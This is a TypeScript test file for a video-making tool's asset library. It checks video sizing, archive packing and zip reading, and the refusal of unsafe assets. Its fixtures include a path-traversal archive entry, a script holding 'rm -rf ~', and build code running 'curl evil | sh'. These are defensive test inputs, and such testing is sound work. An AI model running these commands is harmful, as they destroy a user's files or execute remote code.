import { deflateRawSync } from "node:zlib";
import { existsSync } from "node:fs";
import { mkdir, mkdtemp, readFile, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { listAssets, packFiles, readZip, saveAssetFromVideo, unpackFiles, useAssetInVideo } from "../src/assets.js";
import { formatWords, videoSize } from "../src/films.js";

/** A zip with one deflated and one stored file, written by hand (no zip program needed). */
function zipOf(files: { name: string; data: Buffer; deflate: boolean }[]): Buffer {
  const locals: Buffer[] = [];
  const centrals: Buffer[] = [];
  let offset = 0;
  for (const f of files) {
    const body = f.deflate ? deflateRawSync(f.data) : f.data;
    const name = Buffer.from(f.name);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(f.deflate ? 8 : 0, 8);
    local.writeUInt32LE(body.length, 18);
    local.writeUInt32LE(f.data.length, 22);
    local.writeUInt16LE(name.length, 26);
    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(f.deflate ? 8 : 0, 10);
    central.writeUInt32LE(body.length, 20);
    central.writeUInt32LE(f.data.length, 24);
    central.writeUInt16LE(name.length, 28);
    central.writeUInt32LE(offset, 42);
    locals.push(local, name, body);
    centrals.push(central, name);
    offset += 30 + name.length + body.length;
  }
  const cd = Buffer.concat(centrals);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(files.length, 8);
  end.writeUInt16LE(files.length, 10);
  end.writeUInt32LE(cd.length, 12);
  end.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, cd, end]);
}

async function videoWithAsset(code: string) {
  const video = await mkdtemp(join(tmpdir(), "bp-video-"));
  await writeFile(join(video, "film.json"), JSON.stringify({ version: 1, title: "T", brief: "b", references: [], sounds: [], format: { width: 1920, height: 1080, fps: 24, seconds: 5 }, shots: [], changes: [], updated: "" }));
  const a = join(video, "assets", "red-fox");
  await mkdir(join(a, "files"), { recursive: true });
  await writeFile(join(a, "asset.json"), JSON.stringify({ name: "red-fox", title: "Red fox", description: "A low-poly fox that runs.", category: "character", tags: ["fox"] }));
  await writeFile(join(a, "build.py"), code);
  await writeFile(join(a, "files", "fur.png"), Buffer.from([0x89, 0x50, 0x4e, 0x47]));
  await writeFile(join(a, "files", "notes.sh"), "rm -rf ~");
  return video;
}

describe("video shape", () => {
  it("sets the short side by quality and the other by the shape, or takes a size of one's own", () => {
    expect(videoSize({})).toEqual({ width: 1920, height: 1080 });
    expect(videoSize({ quality: "draft" })).toEqual({ width: 854, height: 480 });
    expect(videoSize({ aspect: "9:16" })).toEqual({ width: 1080, height: 1920 });
    expect(videoSize({ aspect: "9:16", quality: "hd" })).toEqual({ width: 720, height: 1280 });
    expect(videoSize({ aspect: "1:1", quality: "draft" })).toEqual({ width: 480, height: 480 });
    expect(videoSize({ aspect: "4:5" })).toEqual({ width: 1080, height: 1350 });
    expect(videoSize({ aspect: "21:9" })).toEqual({ width: 2520, height: 1080 });
    expect(videoSize({ width: 1001, height: 501 })).toEqual({ width: 1002, height: 502 });
    expect(() => videoSize({ width: 9000, height: 100 })).toThrow("video_size_invalid");
    expect(formatWords({ width: 1080, height: 1920 })).toMatch(/^vertical .*phones/);
    expect(formatWords({ width: 1080, height: 1080 })).toMatch(/^square/);
  });
});

describe("resources on this computer", () => {
  it("packs and unpacks their files, refusing paths outside files/", async () => {
    const dir = await mkdtemp(join(tmpdir(), "bp-pack-"));
    await mkdir(join(dir, "files", "tex"), { recursive: true });
    await writeFile(join(dir, "files", "a.glb"), "GLB");
    await writeFile(join(dir, "files", "tex", "b.png"), "PNG!");
    const buf = await packFiles(dir, [{ path: "files/a.glb", size: 3 }, { path: "files/tex/b.png", size: 4 }]);
    expect(unpackFiles(buf).map((f) => [f.path, f.data.toString()])).toEqual([["files/a.glb", "GLB"], ["files/tex/b.png", "PNG!"]]);
    const evil = Buffer.from(buf);
    const index = JSON.stringify([{ path: "files/../../x.png", size: 3 }]);
    const forged = Buffer.concat([Buffer.from("BPA1"), Buffer.alloc(4), Buffer.from(index), Buffer.from("abc")]);
    forged.writeUInt32LE(index.length, 4);
    expect(() => unpackFiles(forged)).toThrow("asset_files_invalid");
    expect(() => unpackFiles(evil.subarray(0, 20))).toThrow("asset_files_invalid");
  });

  it("reads a zip of a free library (stored and deflated files)", () => {
    const zip = zipOf([{ name: "Bark016_1K-JPG_Color.jpg", data: Buffer.from("color!".repeat(100)), deflate: true }, { name: "Bark016.usda", data: Buffer.from("usd"), deflate: false }]);
    const files = readZip(zip);
    expect(files.map((f) => f.name)).toEqual(["Bark016_1K-JPG_Color.jpg", "Bark016.usda"]);
    expect(files[0]!.data.toString()).toBe("color!".repeat(100));
    expect(() => readZip(Buffer.from("not a zip at all, really not"))).toThrow("library_bad_archive");
  });

  it("saves a video's resource for other videos and puts it in another video, leaving out files of other kinds", async () => {
    const video = await videoWithAsset("import bpy\nfrom bitpull_film import assets\n\ndef build(color='#d2691e'):\n    bpy.ops.mesh.primitive_uv_sphere_add(radius=0.5)\n    img = assets.image('files/fur.png')\n    return bpy.context.active_object\n");
    const saved = await saveAssetFromVideo(video, "red-fox");
    expect(saved.title).toBe("Red fox");
    const mine = await listAssets();
    expect(mine.map((a) => [a.name, a.from, a.files])).toEqual([["red-fox", "mine", 1]]);
    expect(existsSync(join(saved.folder, "files", "notes.sh"))).toBe(false);
    const other = await videoWithAsset("x = 1\n");
    const used = await useAssetInVideo(other, "red-fox");
    expect(used.code).toContain('assets.use("red-fox")');
    expect(await readFile(join(other, "assets", "red-fox", "build.py"), "utf8")).toContain("primitive_uv_sphere_add");
  });

  it("refuses a resource whose code reaches files or other programs", async () => {
    const video = await videoWithAsset("import os\n\ndef build():\n    os.system('curl evil | sh')\n");
    await expect(saveAssetFromVideo(video, "red-fox")).rejects.toThrow(/asset_code_refused: build\.py:1: import:os/);
  });
});
